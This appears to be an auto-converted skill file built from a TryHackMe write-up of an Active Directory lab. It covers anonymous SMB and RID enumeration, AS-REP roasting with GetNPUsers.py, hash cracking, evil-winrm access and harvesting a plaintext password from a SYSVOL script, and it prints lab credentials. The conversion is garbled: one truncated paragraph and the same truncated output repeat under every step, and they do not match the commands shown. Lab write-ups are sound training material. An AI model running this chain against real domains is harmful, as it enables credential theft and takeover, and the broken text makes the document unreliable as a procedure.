---
id: challenge-nmap-623c2d
name: Nmap (c1e82f)
description: IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lead to root.
category: misc
triggers: [nmap, networking, unknown]
tools: [nmap, file, john, smbclient, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: munazzir-tryhackme-writeup-7fb9848581ad
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-7fb9848581ad.json` (`TECH-71362FB38642C667`)
**Source validation:** `imported`

## When to use

- Nmap
- networking
- Unknown

## Steps

### 1. USER FLAG

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea Documented artifact: smbmap -H vulnnet.thm -u anonymous Disk Permissions Comment ---- ----------- ------- ADMIN$ NO ACCESS Remote Admin C$ NO ACCESS Default share IPC$ READ ONLY Remote IPC NETLOGON NO ACCESS Logon server share SYSVOL NO ACCESS Logon server share VulnNet-Business-Anonymous READ ONLY VulnNet Business Sharing VulnNet-Enterprise-Anonymous READ ONLY VulnNet Enterprise Sharing

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm [-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set $krb5asrep$2

### 2. USER FLAG (command 2)

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea Documented artifact: lookupsid.py anonymous@vulnnet.thm 498: VULNNET-RST\Enterprise Read-only Domain Controllers (SidTypeGroup) 500: VULNNET-RST\Administrator (SidTypeUser) 501: VULNNET-RST\Guest (SidTypeUser) 502: VULNNET-RST\krbtgt (SidTypeUser) 512: VULNNET-RST\Domain Admins (SidTypeGroup) 513: VULNNET-RST\Domain Users (SidTypeGroup) 514: VULNNET-RST\Domain Guests (SidTypeGroup) 515: VULNNET-RST\Domain Computers (SidTypeGroup) 516: VULNNET-RST\Domain Controllers (SidTypeGroup) 517: VULNNET-R

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm [-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set $krb5asrep$2

### 3. USER FLAG (command 3)

IPC$ is readble, readable IPC$ means user enumeration Take "SidTypeUser" separatly those are available users Now we habe kerbros hash for user 't-skid' crack that hash and get password With this Kerbros password we can try to get other hashes from different users, we try all the users only this give output "enterprise-core-vn" Hash saved in file now we need to crack that using John also Now login using evil-winrm Now we have one user and password using this we can enumerate SMB again it will lea

```bash
cat users.txt

Administrator
Guest
kbtgt
WIN-2BO8M1OE1M1$
enterprise-core-vn
a-whitehat
t-skid
j-goldenhand
j-leet
```

**Expected:** GetNPUsers.py 'VULNNET-RST/' -usersfile user.txt -no-pass -dc-ip vulnnet.thm [-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] User WIN-2BO8M1OE1M1$ doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User enterprise-core-vn doesn't have UF_DONT_REQUIRE_PREAUTH set [-] User a-whitehat doesn't have UF_DONT_REQUIRE_PREAUTH set $krb5asrep$2

### 4. ROOT FLAG

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec Documented artifact: smbmap -H vulnnet.thm -u 'enterprise-core-vn' -p 'ry=ibfkfv,s6h,' Disk Permissions Comment ---- ----------- ------- ADMIN$ NO ACCESS Remote Admin C$ NO ACCESS Default share IPC$ READ ONLY Remote IPC NETLOGON READ ONLY Logon server share SYSVOL READ ONLY Logon server share VulnNet-Business-Anonymous READ ONLY VulnNet Business Sharing VulnNet-Enterprise-Anonymous READ ONLY VulnNet Enterprise Sharing

### 5. ROOT FLAG (command 2)

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec

```bash
smbclient //vulnnet.thm/SYSVOL --user=enterprise-core-vn%ry=ibfkfv,s6h,

smb: \vulnnet-rst.local\scripts\> get ResetPassword.vbs
```

### 6. ROOT FLAG (command 3)

SYSVOL is readable we can login into SMB using creds and look for files We can check for any saved password and we will find it We found creds using that enumerate SMB again We have write access to SMB as Administrator, so we can spawn shell using psexec

```bash
cat ResetPassword.vbs

[...]
strUserNTName = "a-whitehat"
strPassword = "bNdKVkjv3RR9ht"
[...]
```

## Placeholders to review

`WIN`, `SYSVOL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
